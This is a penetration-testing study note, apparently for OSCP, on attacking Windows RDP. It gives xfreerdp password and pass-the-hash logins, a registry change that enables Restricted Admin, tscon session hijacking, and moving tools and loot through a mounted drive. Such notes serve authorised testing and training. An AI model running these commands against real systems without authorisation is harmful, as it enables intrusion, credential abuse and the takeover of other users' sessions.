# RDP

## When

Port **3389** is open and you have credentials — or an NTLM hash — for a user allowed to log on remotely.

## Goal

Get an interactive desktop session on the target, or use RDP as a lateral movement path with a hash.

## How it works

RDP gives a graphical session, not a shell. It is useful when:

- the target has no WinRM and SMB execution is blocked;
- you need to read a file, use a GUI tool, or interact with an application;
- you want to reach a network that only the target can see (RDP session + browser or tools on the target).

```text
3389/tcp
User must be in "Remote Desktop Users" or be local admin
NLA is on by default on modern Windows
```

## Attacks

### 1. Connect with a password

```shell
xfreerdp /v:<ip> /u:<user> /p:'<pass>' /d:<domain> /cert:ignore
```

```shell
xfreerdp /v:<ip> /u:<user> /p:'<pass>' /d:<domain> /cert:ignore +clipboard /drive:share,/tmp/share /size:1600x900
```

> `+clipboard` shares the clipboard, `/drive:share,/tmp/share` mounts a local folder as `\\tsclient\share` on the target. That is how you move tools in and loot out without SMB.

### 2. Pass the Hash (Restricted Admin)

```shell
xfreerdp /v:<ip> /u:<user> /pth:<ntlm> /cert:ignore
```

> Needs **Restricted Admin** mode enabled on the target and NLA off. Without it, the hash is rejected.

```cmd
reg add HKLM\System\CurrentControlSet\Control\Lsa /t REG_DWORD /v DisableRestrictedAdmin /d 0x0 /f
```

> Enables Restricted Admin from an admin shell on the target. `0x0` means "not disabled", i.e. Restricted Admin is allowed.

> Restricted Admin sessions do not cache your credentials on the target, which is why Microsoft introduced it — and why it enables pass-the-hash.

### 3. Session hijacking

With SYSTEM on the host, take over another user's session:

```cmd
query user
tscon <session-id> /dest:<your-session-id>
```

> `query user` lists the sessions with their IDs. `tscon` attaches the target session to yours. Needs SYSTEM, so it is a post-exploitation step, not an entry point.

### 4. From Windows

```cmd
mstsc /v:<ip>
```

> Native client. Use it when you are already on a Windows host; it prompts for credentials.

## Useful xfreerdp flags

```text
/v:<ip>[:port]            target
/u:<user> /d:<domain>     credentials
/p:'<pass>'               password
/pth:<ntlm>               pass the hash (Restricted Admin)
/cert:ignore              skip the certificate warning
+clipboard                shared clipboard
/drive:share,/tmp/share   mount a local folder
/dynamic-resolution       resizable window
/size:1600x900            fixed size
/f                        fullscreen
/admin                    console session
/sec:nla|tls|rdp          force the security layer
+auto-reconnect           reconnect on drop
```

## Common errors

| Message                                                         | Cause                                | Fix                                  |
| --------------------------------------------------------------- | ------------------------------------ | ------------------------------------ |
| `ERRCONNECT_CONNECT_TRANSPORT_FAILED`                           | wrong port, or 3389 filtered         | check the port with `nmap`           |
| `ERRCONNECT_LOGON_FAILURE`                                      | wrong user, password or domain       | try `DOMAIN\user` and `./user`       |
| `ERRCONNECT_SECURITY_FAILURE`                                   | NLA mismatch                         | try `/sec:tls` or `/sec:rdp`         |
| `Account restrictions are preventing this user from signing in` | user not in Remote Desktop Users     | add the user, or use another account |
| certificate warning                                             | self-signed certificate              | add `/cert:ignore`                   |
| hash rejected                                                   | Restricted Admin disabled, or NLA on | enable it with the `reg add` above   |

## RDP as a pivot

```text
1. Connect to the target with RDP
2. From the desktop, open a browser or a tool that reaches the internal network
3. Move files with the mounted drive (\\tsclient\share)
```

> Slower than a tunnel, but it works when you cannot upload a pivot tool and the target has a GUI.

## Next

| Finding | Go to |
| --- | --- |
| Desktop session | read files, use GUI tools, pivot from the desktop |
| Need a shell instead | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/WinRM\|WinRM]] |
| Have a hash, no Restricted Admin | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass the Hash\|Pass the Hash]] over SMB |
| Need the hash | [[OSCP/TTP/🗄️ Active Directory/Credential Access/LSASS\|LSASS]] |

## Related

- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/3389 RDP/RDP|RDP — service enumeration]]
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/3389 RDP/RDP Attacks|RDP Attacks]]
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/3389 RDP/Tools/xfreerdp|xfreerdp]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass the Hash|Pass the Hash]]
- [[OSCP/TTP/🗄️ Active Directory/Playbook|Assumed Breach]]
